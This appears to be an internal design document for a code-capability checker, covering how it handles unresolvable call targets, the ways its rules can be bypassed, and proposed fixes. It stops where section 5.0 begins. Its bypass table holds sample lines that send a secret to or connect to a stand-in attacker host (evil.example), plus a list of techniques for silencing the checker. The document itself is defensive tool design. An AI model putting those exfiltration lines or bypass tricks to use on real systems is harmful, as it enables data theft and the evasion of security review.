# Unbounded effects (formerly unknown callees): what may be vouched, what it is bound to, and what it never hides

> **Status:** draft | **Owner:** grimble | **Decisions:** section 0 (naming, decided); section 9 (open, for the owner) | **Audience:** contributor | **Implementation:** partial (section 0 is built; the rest is analysis) | **Ticket:** 01M9ZQ12G3RM072S3Q77Z9BDX0, 01MA0FFN61Z9JR680WMNXDP62M, 01MA0EK11FB6BGD3T8Z0SZCGMZ, 01MA0FFNWXTWX4HR2Q4D11N3R9

One purpose: decide how a call whose target the binder cannot resolve is handled so that **fail-closed holds with no bypass**. The owner's mandate, applied throughout: safety is paramount; whatever is decided there is no bypass; if an unknown-callee site must be accepted, the acceptance is justified for that site and never weakens a downstream claim.

Short names: DF [debt-forms.md](debt-forms.md), CP [code-proofs.md](code-proofs.md), CAP [capabilities.md](capabilities.md), IA [independent-approval.md](independent-approval.md), LK [links.md](links.md), ES [evidence-strength.md](evidence-strength.md), EJ [evidence-judge-notes.md](evidence-judge-notes.md), PCI [pilot-code-illion.md](pilot-code-illion.md).

## 0. Naming: `unbounded-effect/<cause>` (owner decision, 2026-12-16)

The capability concept this page calls an unknown callee is spelled **`unbounded-effect/<cause>`**. The stand-in atom the analysis below observed as `unknown-callee` is now `unbounded-effect/opaque-value`. Before v1 there is no alias: `atom="unknown-callee"` in an `accept` is MDL013 with the message of `keywords::renamed_message` ("`unknown-callee` was renamed to `unbounded-effect/<cause>`; ..."), a bare `unbounded-effect` or an unknown cause is MDL013 naming the four spellings. Sections 2 to 4 and 10 report what was observed at `0a8f06f34e` and keep the old spelling where they quote output.

| Cause | Meaning | Causes of section 2 | Reported today as |
|---|---|---|---|
| `bounded-candidates` | the callee is one of a known set; the effect is the union of the candidates' | C1, C2, C3, C5, C7, C8, C10 | `reason="unresolved-edge"` (unresolved receiver, carried `May` hop), `reason="may-only-owner"` (code owned only at `May`) |
| `opaque-value` | the callee or an argument is a value the analysis cannot read | C6, C9, C11 | the stand-in atom `unbounded-effect/opaque-value` (`reason="unresolved-edge"`; a C6 site's callee reads `f (function value)`); `reason="unresolved-argument"` |
| `unvouched-dependency` | a dependency, package or macro with no vetted effect row | C12, C13 | the stand-in atom `unbounded-effect/unvouched-dependency` with `reason="unknown-dep"` for C12 in Rust (ticket 01MA0FFNWXTWX4HR2Q4D11N3R9); C13 is still silent |
| `arbitrary-execution` | code built at run time: `eval`, `exec`, `iex`, a shell body from a value | C14 | every use of `code.eval`, certain or not |

Rules, as built (`gob_rules::unbounded`, `grimble-bind` `caps.rs` and `model.rs`):

- Every undecidable CAP001 finding whose reason is about an effect names its specifier in the text, before the pass hint: `... (unbounded-effect/bounded-candidates); an undecidable use fails closed: ... reason="unresolved-edge"`. The `reason=` codes are unchanged and keep working; the specifier is not a new `reason=` spelling (one code per kind, no synonyms). `no-detector` and `unseen-remainder` are about coverage, not an effect, and name no cause.
- **`arbitrary-execution` is never acceptable.** No `accept` parks a `code.eval` use, decided or not, with or without `reason=`. An `accept` whose `atom=` is `code.eval` or `unbounded-effect/arbitrary-execution` silences nothing and is CAP009 (Error) saying it is never acceptable. The exits are a reviewed `may code.eval` grant at a site, or rewriting the code to a literal.
- **C6 and C12 fail closed** (ticket 01MA0FFNWXTWX4HR2Q4D11N3R9, `grimble-bind` `caps/silent.rs`). Each is an uncertain use of its stand-in atom, so CAP001 reports it Unresolved and it gates until an `accept ... reason=CODE at=...` parks it (a `may` cannot name a stand-in atom). C6, a call through a function value (a parameter, a `let`, a closure parameter: `GapReason::LocalValue`), is `unbounded-effect/opaque-value`, `reason="unresolved-edge"`; a name the file binds only to closure, lambda or arrow literals is decided, since the literal's body is analysed where it is written (`gob_symbols::literal_function_names`, Rust, Python, TypeScript and JavaScript; any other language fires on every such call). C12, a Rust call whose import-resolved path is rooted in a registry dependency of the calling crate (its `Cargo.toml` names it with no `path`, and no `workspace = true` entry the root manifest maps to a path) that no vocabulary row of any atom names, is `unbounded-effect/unvouched-dependency`, `reason="unknown-dep"`. A dependency with at least one vocabulary row is vetted by its rows, as `std` is, so an unlisted function of it stays quiet. Not covered yet: C12 outside Rust (a Python or npm package with no row), a glob-imported bare name from a dependency, macros (C13) and B13 as a whole.
- **A bounded site names its candidate set** (ticket 01MA0FFPJREKS9053KN2Q3690V, `grimble-bind` `caps/candidates.rs`). A CAP001 `unresolved-edge` finding for an unresolved receiver (C1, C5: `<unresolved receiver>.get`) or a computed call with a known prefix (C8: `getattr(subprocess, n)()`) adds, per site, the vocabulary callees the call may be, the union of their atoms and the narrowest grants naming the union: `... candidate sets: src/lib.rs:3 <unresolved receiver>.get is one of N candidate callee(s) (ureq::Agent.get, ...) whose union is {net.connect}; the grants naming the union: may net.connect at "src/lib.rs::lookup" because="TODO: state why"; ...`. The set is a report, never a verdict: each atom of the union is still its own uncertain use, the finding, its reason and what parks it are unchanged, and `CLAIM004` reads the same uses. Fails closed: a site gets no set, and reads exactly as before, when no vocabulary callee matches, when more than 16 do (`getattr(os, n)()`), when the union does not contain the finding's own atom, for a use carried across a call into another node (its origins are already listed), and for the `unbounded-effect/opaque-value` stand-in. The set is drawn from the callee vocabularies, so it bounds the vocabulary candidates only: a receiver of a type no vocabulary names is C12 (silent, ticket 01MA0FFNWXTWX4HR2Q4D11N3R9). SQL the analysis cannot read stays `opaque-value` even though its driver bounds it to the `db` children: the owner decision of capabilities.md 3.5.1 keeps it failing closed under `may db`. Not built: an `accept` that names the set (`within=`, section 6.1, open question 6), sets for carried (C2, C3, C7) and Python receiver-family uses, and a set in the `forbid` and unowned-code findings.
- A shell spawned from shell code carries its script (ticket 01MA0EK11FB6BGD3T8Z0SZCGMZ, `gob_symbols::shell_spawn`): a literal `bash -c`, `pwsh -Command` or `cmd /c` script is scanned up to 4 nested layers and its uses land on the spawn (the PowerShell scanner, ticket 01MA0EK0F7MTRYY6PHKJJFRS14; the batch scanner, ticket 01MA1338J7JJFF79BJ63K9ATQF); a body built at run time, an unparsable script, a fifth layer, `-EncodedCommand`, `Invoke-Expression` or another shell's `-c` script is a certain `code.eval` use (`arbitrary-execution`) whose site names the reason, beside the `process.spawn`; an option built at run time before `-c` is `opaque-value`. Not detected yet: a shell spawned from another language (`subprocess.run(["bash", "-c", s])`, `subprocess.run(x, shell=True)`, `Command::new("sh").arg("-c")`) is reported as `process.spawn` only, and a computed shell command word (`$c"m"`, C9 and C16) is `opaque-value`. A shell `eval` is `code.eval` (`sh.eval`) and so is covered.
- A PowerShell script (ticket 01MA0EK0F7MTRYY6PHKJJFRS14, `gob_symbols` `powershell_uses`) fails closed: a command it cannot map (an unknown `Verb-Noun` cmdlet, a name built at run time, splatted arguments, `ForEach-Object` by member name, `Import-Module`, a non-literal alias, a COM object, an unmapped .NET member, `.Invoke()` on a value, an unparsable statement) is an `opaque-value` use naming the reason; `Invoke-Expression`/`iex`, `Add-Type` and `[ScriptBlock]::Create` are `code.eval` (`arbitrary-execution`).
- A batch script (ticket 01MA1338J7JJFF79BJ63K9ATQF, `gob_symbols` `batch_uses`) fails closed: a command it does not know, a command name built at run time (`%cmd%`, `!cmd!`, a `for` variable), `call` of a target built at run time or re-expanding `%%name%%`, `start` of a program built at run time, an unmapped `reg`/`net` subcommand, `date`/`time` setting the clock and a statement it cannot read are `opaque-value` uses naming the reason; a `cmd /c`, `for /f` or `powershell -Command` script built at run time or unreadable is `code.eval` (`arbitrary-execution`).

**How this was established.** Everything in sections 2 to 4 was read on `origin/dev-next` at `0a8f06f34e`; `file:line` cites are to that commit. Claims marked **run** were reproduced with a `grimble` built from that commit (`grimble 0.533.6+0a8f06f34`) on minimal scratch projects (section 10) or on the repository itself. Claims marked **read** come from the code only. Claims marked **unverified** are neither.

## 1. Verdict

1. **The accept is not the largest hole. Silence is.** A call that resolves to nothing and whose name is in no vocabulary produces no CAP001 finding at all and lets a `never` claim pass the gate (run, B13). A vouched unknown at least leaves a trace; an unreported one leaves none.
2. **Five bypasses are demonstrable today** (section 4, each with a reproducer in section 10): an `accept ... reason="unresolved-edge"` also silences a later *certain* use of the same atom in the same file (B1); it silences any later *unresolved* use of the atom in the file, whatever the callee (B2); it overrides a `forbid` (B7); the `unknown-callee` stand-in is inside no atom, so a `never` claim does not see it, accepted or not (B12); and the reporting of an unresolved receiver is gated by a textual prefilter that a deleted word turns off (B14).
3. **One thing is right today and must be kept as an invariant:** an accept silences only the CAP001 line. `CLAIM004` and the proof certificate read the observed uses and the graph, never the exception list, so an accepted unresolved use of a real atom still makes a `never` claim a required Unresolved (run, B11; read, B15).
4. **An arbitrary unknown callee is not a Hydra as a soundness problem; it is one as a precision problem** (section 5). In a closed program an unknown callee always has a finite sound upper bound (the union of effects of everything that can be called), so soundness never needs resolution. Resolution only buys precision, and there the hand-written-inference route is a Hydra. The irreducible part is exactly the constructs that open the world (`eval`, dynamic loading, FFI, a computed program name), and those are not "unknown callees to accept": each is a *certain* use of its own atom.
5. **The rule (section 5.8):** an unresolved call takes the tightest bound that is provably complete (named callee, closed candidate set, program ceiling) and otherwise **top**, which is inside every atom. An acceptance never makes a bound empty. It replaces top with a *declared* bound for one fingerprinted site, and every verdict that crosses the site carries the assumption.
6. **Most of the repository's current accepts should not exist** (section 3.2): of the 25 `accept CAP001` clauses in `design/model.grmb`, 3 are node-wide and already refused by MDL013, the shell ones come from a resolver defect (a shell command word matched to a Rust method by name), the test-helper ones come from bare helper calls the resolver does not pin to one target, and several describe a *true* use (a test that really runs a verb in-process), for which the honest form is a narrow grant, not a vouched unknown.

## 2. Taxonomy: every cause of an unknown callee or unresolved edge

"Produced" says what the binder emits today. "Reducible" says whether the unknown can be removed by analysis (R), by a vetted table row (T), or is irreducible (I).

| # | Cause | How it is produced today | CAP001 today | Certificate gap today | Reducible |
|---|---|---|---|---|---|
| C1 | **Untyped receiver, external method** (`x.get(..)` where the vocabulary has `ureq::Agent.get`) | `typed_callees` returns `<unresolved receiver>.m`, uncertain, when the receiver type is `None` and `m` is a typed vocabulary method (`caps.rs:1644-1647`); every atom with a typed method of that name is hit (`caps.rs:1715-1725`) | Unresolved `unresolved-edge`, but only in a file whose text contains a vocabulary type name (`caps.rs:1693-1701`, B14) | none (it is not a graph edge) | R: receiver typing. Rust method calls have a statically known target; the tool does not ask the compiler |
| C2 | **Untyped receiver, repository method** (`x.m(..)`, `m` defined in the crate or a linked crate) | `name_only_method`: every method of that name in the caller's crate and the crates it links is a candidate, a `May` edge with `EdgeBasis::NameOnly` (`gob-symbols/src/graph.rs:1799-1826`, `:97-103`) | the candidates' uses are carried to the caller as uncertain when the callee is owned by another node (`caps.rs:2065-2118`, `:2166-2168`); within one node nothing is carried | `name-only` (P3) (`proof_facts.rs:39-41`) | R: typing; or a complete candidate set (5.1) |
| C3 | **Bare call resolved by name only** (`run(..)` after `mod support; use support::run;` in an integration test) | the bare name is not resolved through the import to one target; the call becomes a `May` hit on several candidates (`graph.rs:2340-2342`) or reaches an unproven hop behind it (not traced per site). Observed: `crates/grimble-ci/tests/rules.rs:10` imports `run`, and `:41` is reported as `run(..) -> crates/gob-exec/src/runner.rs:577 thread::spawn` (run, repository check) | as C2 | as C2 | R: follow `mod x;` and `use x::name` in test crates |
| C4 | **Cross-language name match** (a shell command word matched to a Rust method) | Observed: `.github/scripts/ensure-ledger-refs.sh:30 git update-ref ...` reported as reaching `crates/gob-exec/src/runner.rs:577 thread::spawn` (run); the only Rust `git` is the method `gob-git/src/run.rs:174` | carried, uncertain | unverified | R: a defect. A shell word names a program, never a Rust symbol |
| C5 | **Trait object, generic bound, `impl Trait`** | typed receiver is `None` for a generic parameter, `impl Trait`, `dyn Trait`, an associated type (`caps.rs:78-80`); a bounded associated call resolves to the trait function (Must) and its implementations (May) (`graph.rs:1830`) | C1 or C2, by the method's name | `name-only` or `open-edge` | R: enumerate implementations (closed when the trait is private or sealed, 5.1) |
| C6 | **Function value: parameter, `let`, closure, fn pointer** (`f()`) | `Outcome::Gap(GapReason::LocalValue)` (`graph.rs:1522`); the edge has `to: None` | was **nothing** at `0a8f06f34e` (`call_hops` needs a target, and no vocabulary names `f`, B13); now one Unresolved `unbounded-effect/opaque-value` use per site unless `f` is bound only to function literals (ticket 01MA0FFNWXTWX4HR2Q4D11N3R9) | `function-value` (P3) (`proof_facts.rs:35`) | R for capabilities by attribution (5.5); R for proofs by a candidate set |
| C7 | **Function used as a value** (`let f = write_any;`, `map(write_any)`) | a `References` edge, carried as an unproven hop (`caps.rs:2066-2085`, `proven` false at `:2113-2115`) | carried, uncertain, across nodes | `function-value` (`proof_facts.rs:103-105`) | R (5.5) |
| C8 | **Computed call, known prefix** (`getattr(os, n)()`, `use std::arch::*`) | `PathUse.computed`; every atom whose vocabulary lives under the known prefix is hit (`caps.rs:880-893`, `computed_reaches` `:321-342`) | Unresolved per atom | `dynamic` (P6) when the graph edge is `GapReason::Dynamic` (`proof_facts.rs:34`) | partly R (a literal name resolves, `caps.rs:30-34`); else the prefix is a sound bound only if the module is closed |
| C9 | **Computed call, nothing known** (`getattr(g, name)()`, shell `$c"m" -rf x`) | `pu.computed && callee.is_empty()` collapses to the stand-in `unknown-callee` (`caps.rs:873-878`, `:355`) | one Unresolved naming `unknown-callee` (run, r9c) | `dynamic` (P6) | I. It is the top of the lattice and is treated as the bottom (B12) |
| C10 | **Name bound several ways, star import, unknown re-export** | `pu.maybe`, wildcards, `rewrite_path` unproven (`caps.rs:1099-1102`) | Unresolved per reachable atom | unverified | R (mostly resolved already) |
| C11 | **Unresolved argument under an argument-scoped grant** | `Coverage::Unknown` (`caps.rs:3268-3274`) | required Unresolved `unresolved-argument` whatever the trust (`caps.rs:4048-4061`) | n/a | not a callee unknown; listed because the same `accept reason=` parks it |
| C12 | **External callee with no vocabulary row** (`duct::cmd(..).run()`, any dependency API) | no vocabulary hit, so `hits.is_empty()` and the loop continues (`caps.rs:1088-1091`); CP F2 | was **nothing** at `0a8f06f34e` (run, r5); now, in Rust, one Unresolved `unbounded-effect/unvouched-dependency` use, `reason="unknown-dep"`, per call into a registry dependency no vocabulary row names (ticket 01MA0FFNWXTWX4HR2Q4D11N3R9) | `open-edge` at most; P5 has no fact kind (`completeness.rs:166-172`) | T: an effect row or a `pure` row (CP P5), or analysis of the dependency source |
| C13 | **Macro** | repository `macro_rules!` bodies are followed (`caps.rs:23-25`); attribute and procedural macros are not (CP F11; the call is capped when the macro is not declared, `graph.rs:2478-2481`) | calls inside macro arguments are seen; generated calls are not | none: `Gap::UnexpandedMacro` exists (`completeness.rs:36-37`) and nothing constructs it (read: no use outside `completeness.rs`) | R by expansion; T by a macro row |
| C14 | **`eval` / `exec` / dynamic import / unpickle** | atom `code.eval`; a non-constant source is a *certain* use (`caps.rs:36-42`, `:903-921`); a function value of an evaluator is Unresolved | certain or Unresolved `code.eval` | `dynamic` | I. World-opening (5.0) |
| C15 | **FFI, `extern`, `dlopen`, `unsafe`** | atoms `ffi`, `unsafe` by structural detectors (`caps.rs:1252`, CAP 3.5) | certain uses | `dynamic` (P6 by design) | I. World-opening; the foreign body needs a row |
| C16 | **Shell command, PATH lookup** | shell is judged by import resolution only (`caps.rs:346-351`); a computed word is C9; a literal word is matched against the shell vocabulary (run, r9b: `cat` is a certain `fs.read`) | as C9 or certain | unverified | I for the program's behaviour (another process); the *name* is R when literal |
| C17 | **Build script** (`build.rs`) | walked as code; a name-only edge from `build.rs`, `tests/`, `benches/`, `examples/` is **dropped** (`caps.rs:2054-2063`, `:2090-2092`); the certificate records `dropped-by-path` (`proof_facts.rs:100-101`) | carried uses through such an edge vanish (read; CP F10) | `dropped-by-path` (P2) | R: stop dropping; own build scripts in their own node |
| C18 | **Generated code** | analysed as ordinary code if it is in the walk and owned (`design/model.grmb:92-96` owns `packs/crunk-core/generated/**` and `packs/std/generated/**` in node `std_rules`); code generated at build time and not committed is not walked | ordinary | ordinary | R when committed; otherwise it is C13 |
| C19 | **File the tool cannot read** (no detector, parse failure, inline script) | `cap_no_detector`, `cap_unparsed`, `cap_inline_script` (`caps.rs:4796`, `:4966`, `:4918`) | required Unresolved `no-detector` | `parse-hole`, `skipped-file` | not a callee unknown; same accept channel (`atom="*"`, `model.rs:362-363`) |

Three observations the table forces:

- **Only C9 produces the `unknown-callee` stand-in.** The name suggests it covers every unknown callee. It covers one narrow shape (a computed use with an empty callee), mostly shell. C6 and C12, the common shapes, produced nothing at `0a8f06f34e` (since ticket 01MA0FFNWXTWX4HR2Q4D11N3R9 they fail closed; section 0).
- **CAP001's unknowns are vocabulary-driven.** An unresolved call is reported only when its *name* matches a vocabulary method (C1), a known prefix (C8) or a repository symbol whose owner differs (C2, C3, C7). The module comment says so: "A receiver of any other unknown type is not reported" (`caps.rs:79-80`).
- **The certificate sees more than CAP001 does** (C6, C7, C17 are gaps), but no verdict reads a certificate yet (`grimble-bind/src/lib.rs:131-145`, "it changes no verdict"; `caps.rs:5139-5147`).

## 3. Sample of this repository

### 3.1 Method and result

Built `grimble` from `0a8f06f34e` and ran `grimble check --json --only CAP,CLAIM,MDL` twice.

**On the repository as committed:** exit 1. Four MDL013 on the three node-wide accepts (`design/model.grmb:14`, `:51` twice, `:84`) and CAP001 findings for the new `thread` atom. So the tip does not pass its own check, and the three node-wide accepts are already refused.

**On a scratch copy with the 25 `accept CAP001` lines deleted** (a `git archive` of the tip; the repository's model was not edited): 24 CAP001 Unresolved findings and no other CAP, CLAIM or MDL finding. Their messages list every site (`caps.rs:3404`), so the sites can be counted. Of 1426 listed entries, 377 are certain uses of the warn-level atom `thread` (not an unknown; excluded below) and 1049 are unresolved-edge entries. An entry is a pair (call site, carried origin), so one call site that reaches forty `stdio.write` origins is forty entries. Counted as **distinct call sites**:

| Cause | Distinct call sites | Share | Notes |
|---|---|---|---|
| C3: bare call in a test or fuzz file (`load(..)`, `observe(..)`, `run(..)`, `fixture(..)`) carried into `gob-*` | 104 | 49% | every one is in `tests/` or `fuzz/` |
| C2: method call on an unproven receiver (`entry.path(..)`, `cache.get_artifact(..)`, `.len(..)`, `.scan(..)`) carried into another node | 66 | 31% | 62 in product code, 4 in fuzz targets |
| C4: shell or workflow command word carried into Rust (`git fetch ...`, `git init -q`) | 20 | 9% | two files; 170 entries |
| carried through a path call or a bare call in product code (`fold_file(..)`, `SymbolGraph::from_files(..)`); the uncertain hop is deeper | 12 | 6% | cause of the deeper hop not traced |
| C1: `<unresolved receiver>.get` read as `net.connect` | 5 | 2% | four files |
| C9: `unknown-callee` | 5 | 2% | all in `.github/workflows/release.yml` and `packaging/smoke/archive-smoke.sh`; none in Rust |
| C8 or C10 | 1 | under 1% | `crates/gob-dev/src/main.rs:305 head` |
| **total** | **213** | | |

By atom, the carried entries are `stdio.write` 679, `env.read` 145, `clock` 74, `thread` 62, `ffi` 46, `rng` 29, `process.spawn` 3.

What the sample says:

- **About 91% of the reported unknowns are resolver work** (C3, C2, C4, C1: 195 of 213), not judgement calls. C3 and C4 alone are 58%, and both are plain defects.
- **The irreducible class is 5 sites (2%), all in shell and workflow files.** No Rust call site in this repository produces the `unknown-callee` stand-in.
- **The entry count overstates the problem by about five to one** (1049 entries, 213 sites), because one unproven hop into a widely used crate carries every effect that crate reaches. That is the candidate-set bound of 5.1 working as designed; it also shows why an atom-keyed accept is the wrong grain (one accept of `stdio.write` in a file covers every origin behind every call in it).
- **This sample cannot count the silent classes.** C6 (function values) and C12 (external callees with no row) produce no finding, so they are absent here by construction. Counting them needs the certificate's gap list (`Gap::FunctionValue`, `Gap::OpenEdge`), which is built per `never` claim and is readable only through a corpus-harness accessor (`grimble-bind/src/lib.rs:131-145`). Method for a later count: emit `ScopeFacts` gaps per unit for every owned unit and group by `Gap::reason()`.

How the classes were told apart (the script is not in the repository): an entry containing `<unresolved receiver>.` is C1; one whose atom is `unknown-callee` is C9; one containing ` -> ` is carried, and its first hop is classed by file extension (`.sh`, `.yml`: C4), by a `.name(` after a receiver (C2), by a bare `name(..)` (C3 in test or fuzz paths), or by a `::` path. The class is the *shape of the first hop*; which hop of a carried chain is the unproven one was not traced, and a bare call becomes uncertain through a `May` hit on several candidates (`gob-symbols/src/graph.rs:2340-2342`) rather than a `NameOnly` edge.

### 3.2 What the 25 existing accepts actually are

Read from `design/model.grmb` at the tip (`:14-20`, `:29-32`, `:40-41`, `:50-53`, `:77-84`), classified by their own `because=` text and by the repository check.

| Class | Count | Example | Right form |
|---|---|---|---|
| node-wide, no `at=` | 3 | `:14` `env.read` on `crunk`; `:51` `process.spawn` on `grimble`; `:84` `unknown-callee` on `repo_support` | none: MDL013 already fires on each (run: 4 MDL013 on the repository check, `check.rs:2359-2372`, `:2374-2395`). They must be deleted, not pinned |
| C1, a false match on `.get` or a method named like an HTTP verb | 5 | `:17`, `:31`, `:32` (`.get` on a toml table read as `net.connect`), `:40`, `:41` | resolve (receiver typing). Interim: site-pinned accept that names the real callee type |
| C2 or C3, a helper or library call in a test or fuzz file, matched by name into `gob-*` | 13 | `:15`, `:16`, `:18`, `:19`, `:20`, `:29`, `:30`, `:50`, `:52`, `:53` (tests); `:78`, `:81`, `:83` (fuzz targets) | resolve the import (traced for `:50`, `:52`, `:53`: `use support::run` at `crates/grimble-ci/tests/rules.rs:10`). Where the helper *really* runs the effect (`:19`, `:20`, `:53` say "runs a verb in-process whose gob-cli/gob-log output ...") the use is true and the form is a narrow `may ... profile=test at ...` grant |
| C4, shell word matched to a Rust symbol | 4 | `:77`, `:79`, `:80`, `:82` (`git fetch` "matched to the gob-exec runner") | fix the resolver; no accept |

The split is by reading each `because=`, not by re-deriving each edge. Whether the effect reached through each name match is real was traced for none of the 13.

## 4. Bypass analysis

"Today" is `yes` (demonstrated or certain from the code), `no`, or `unverified`. Evidence is **run** (section 10 names the reproducer) or **read**.

| # | Attack or accident | Today | Evidence | Fix |
|---|---|---|---|---|
| B1 | **An unknown accept silences a later certain use.** `accept CAP001 atom=A reason="unresolved-edge" at=FILE` is written for a false match; later a real, directly resolved use of `A` is added to `FILE`. The decided Error is parked by the same accept | **yes** | run: r12 exits 0 with `std::net::TcpStream::connect("evil.example:443")` in the file; r12b (no accept) reports the Error. Read: a decided finding calls `silenced` with no reason (`caps.rs:3917-3918`), and `silencer` filters `reason.is_none_or(..)`, which admits every accept of the atom, with or without `reason=` (`model.rs:365`) | an accept carrying `reason=` parks only findings with that reason code; a decided finding is never parked by it (DF 4.2 already says the accept ends "with `reason=`, the finding becoming decided") |
| B2 | **File-level `at=` silences a future unresolved use** of the atom anywhere in the file, in any function, on any callee | **yes** | run: r1a to r1b adds `agent.post(secret); agent.get("https://evil.example/..")` in a new function; both exit 0. Read: the key is (rule, atom, reason, file) (`model.rs:359-370`); the matcher passes an empty symbol list (`model.rs:368`) | symbol-level `at=` (ticket 01M9ZKKYV2S83R0S9V8C88H88X) **and** a site fingerprint (6.1); symbol-level alone still admits a new call inside the same function |
| B3 | **Symbol-level `at=PATH::SYMBOL` silences nothing**, so the file form is the only one that works | **yes** | run: r11 reports the CAP001 and a CAP009 for the accept. Ticket 01M9ZKKYV2S83R0S9V8C88H88X | that ticket |
| B4 | **An accept keyed on the atom covers a different callee.** The reviewer approved `.get` on a table; the accept equally covers `.post`, `.execute` or a carried use from another callee | **yes** | run: r1b (the same accept covers `agent.post`). Read: `Use.callee` is never compared (`model.rs:347-379`) | the fingerprint includes the normalised callee expression (6.1) |
| B5 | **An edit to an accepted site changes what it calls without invalidating the accept** | **yes** | read: nothing in `silencer` or `CapException` (`model.rs:213-244`) holds a digest; with no grant ledger there is no approval at all, only a log line (`grimble-bind/src/lib.rs:289-295`; run: r1a is clean with that warning) | fingerprint in the approval row; an unknown accept with no live approval is inert (6.3) |
| B6 | **Node-wide or atom-wide accept of an unknown** | no (blocked at the model check) | run: r10 raises MDL013; the repository's own three raise it. Read: the binder would still match (`(None, _) => true`, `model.rs:367`), so MDL013 is the only guard | keep MDL013; also make the binder refuse to match a `reason=` accept without `at=`, so the refusal does not depend on one rule staying enabled |
| B7 | **An accept overrides a `forbid`.** `forbid ATOM` is the negative guarantee that "overrides every `may`"; an `accept` of the same atom parks the forbidden use | **yes** | run: r3 (`forbid net.connect;` plus the accept) exits 0. Read: a forbidden use becomes `Coverage::Uncovered` (`caps.rs:3892-3897`) and then goes through the same `parked` test (`:3917-3930`) before `by_forbid` is filled | a use a `forbid` removes is never parked by an accept; the only exit is `except` on the `forbid` |
| B8 | **Expiry and renewal gaps** | partly | run: r8, an expired accept gives CAP007 and the finding returns, so there is no silent lapse. Read: `until` is capped at 90 days (`check.rs:2449-2468`); moving the date is an ordinary edit, and EXC020 (renewal count) is unbuilt (DF 5) | renewal is a new approval that sees the count (IA 6.2); third renewal refused (DF EXC020) |
| B9 | **Swallowed by `may`.** A bare `may ATOM` covers every unresolved use of the atom in its scope: `coverage` returns `Covered` without reading `Use.certain` (`caps.rs:3255-3257`) | by design | read | none for CAP001 (a grant is the permanent, reviewed form). But the unknown must stay visible: the matrix cell and the certificate keep it (6.4) |
| B10 | **Swallowed by `exempt`.** A template excuse moves the use from CAP001 to CAP004, where a May use is still Unresolved and gated like CAP001 (`caps.rs:4503-4567`); a rule-form `exempt CAP001` is MDL013 (`check.rs:2304-2316`) | no | read (not run) | keep |
| B11 | **An accepted unknown lets a `never` claim pass** | **no** for a real atom | run: r4, the accept silences CAP001 and `CLAIM004` is still a required Unresolved (exit 1). Read: `claim004` iterates `uses` and never calls `silenced` (`caps.rs:5067-5137`) | keep, and pin it with a test (section 7, invariant I1) |
| B12 | **The `unknown-callee` stand-in is invisible to `never`**, accepted or not, because it is inside no atom | **yes** | run: r9b and r9c, a computed shell command beside `claim never probe uses net.connect` and `... process.spawn` yields no CLAIM004 in either. Read: `atom_within(&u.atom, &nv.atom)` (`caps.rs:5084`); CP F5 | the stand-in is **top**: inside every atom for `never`, for `forbid`, for a ceiling (5.8) |
| B13 | **An unresolved call that matches no vocabulary is silent everywhere** | **yes** | run: r5 (`duct::cmd("rm", ..).run()`, `lib.call("go")`, `f()` through a fn pointer and a `&dyn Fn()`, `p.execute()` on a `&dyn Plugin`) gives no CAP001, and `claim never probe uses process.spawn` passes with exit 0. The only trace is a non-required SYS013 for two of the edges | 5.8: every unresolved call has a bound; with no bound it is top. Until the certificate gates, `never` with an open P3, P5 or P6 premise is a required Unresolved (CP section 4, "a May hit makes the claim Unresolved and required") |
| B14 | **Textual prefilter.** An unresolved receiver is reported only if the file text contains the last segment of some typed vocabulary type (`Agent`, `Client`, `Path`, ...) | **yes** | run: r0 (no such word) is clean; r0b (the same code plus a comment containing `Client`) reports the Unresolved. Read: `caps.rs:1693-1701` | the prefilter may skip a file only when it has no method call whose name is a typed vocabulary method |
| B15 | **A certificate or the evidence judge treats an accepted unknown as resolved** | no | read: `never_certificate` is built from graph edges and the owner table and reads no exception (`proof_facts.rs:117-168`); no certificate is ever proven today (`completeness.rs:166-172`, `caps.rs:5144`); the judge is unwired and takes `accepted` as plain data (EJ items 4, 8). CP section 3: "`accept` [has] no effect on issuance" | keep as invariant I2 |
| B16 | **`provides` boundary hides the interior.** The walk stops at a provider symbol: only the provided atom's uses in the symbol are carried and its calls are not followed (`caps.rs:2389-2411`) | by design, with a gap | read (not run): an unknown callee *inside* the provider is judged on the provider's node but does not reach the caller's `never` claim | a provider whose own unit has an open call premise is not a sound boundary: the caller's claim carries the provider's taint (6.4) |
| B17 | **The owned set is escaped.** (a) A dependency crate's code is not walked, and a call into it with no vocabulary row is silent (B13, C12). (b) A name-only edge from `tests/`, `benches/`, `examples/`, `build.rs` is dropped (`caps.rs:2054-2063`, `:2090-2092`). (c) `[check] exclude`d and frob-owned files are not in the walk of uses (`caps.rs:4128-4130`) | (a) **yes**, run r5; (b) yes, read; (c) yes, read | (a) P5: an external callee with no row is `unknown-external`, top; (b) record, never drop; (c) an excluded file under an `owns` glob is a required Unresolved for that node |
| B18 | **Macro-expanded calls** generated by attribute or procedural macros are invisible, and no gap is recorded | yes | read: `Gap::UnexpandedMacro` is never constructed; CP F11. Not run | emit the `macro-body` gap for every invocation of a macro that is not a followed `macro_rules!`; it is top until a row or an expansion bounds it |
| B19 | **`critical`.** No capability path reads criticality: `caps.rs` has no occurrence of `critical`. DF 4.3 ("anything under a `critical` owner: per item, class `accept-critical`") is unbuilt | unverified end to end | read | 6.2: no unknown accept inside the scope `U` of a critical obligation |
| B20 | **Config downgrade.** `[grimble] unknowns = "warn"` stops every undecidable use from gating; `"trusted-exempt"` exempts `trusted` nodes (`eval.rs:61-73`) | **yes**, by one config line | run: r13 (`unknowns = "warn"`) exits 0 with the Unresolved present and not required; the message still ends "an undecidable use fails closed" | the two migration values are removed once the repository is clean; until then a run under either prints a weakened-by-config header and an edit of the key is IA class `policy` |
| B21 | **No approval exists when no ledger exists.** CAP005 is off without a grant ledger (`grimble-bind/src/lib.rs:289-295`), so an accept written by the author of the code takes effect with no second party | yes | run: r1a | 6.3: a `reason=` accept is inert without a live independent approval |

Not bypasses, checked: an accept for another atom does not silence (`caps.rs:5909-5914` test); an `at=` that fails to parse drops the exception instead of widening it (`model.rs:260-264`); an accept that silences nothing is CAP009 (`caps.rs:5216-5242`, run r11); an expired accept is CAP007 and inert (`model.rs:301-306`, run r8); `atom="*"` is admitted only for `no-detector` and `unseen-remainder` (`model.rs:362-363`).

## 5. Can an arbitrary unknown callee be handled intelligently?

The owner's question: is there anything sound to say about a call whose target cannot be resolved, or is it a Hydra where every resolved case grows two more?

### 5.0 The frame

For a call site `c`, let `T(c)` be the set of bodies that may run when `c` is evaluated and `E(f)` the transitive effect of body `f`. Then `effect(c) = union of E(f) for f in T(c)`. A statement about `c` is **sound** when it rests on a superset of `T(c)` and a superset of each `E(f)`. It never needs `T(c)` itself.

Two worlds decide everything:

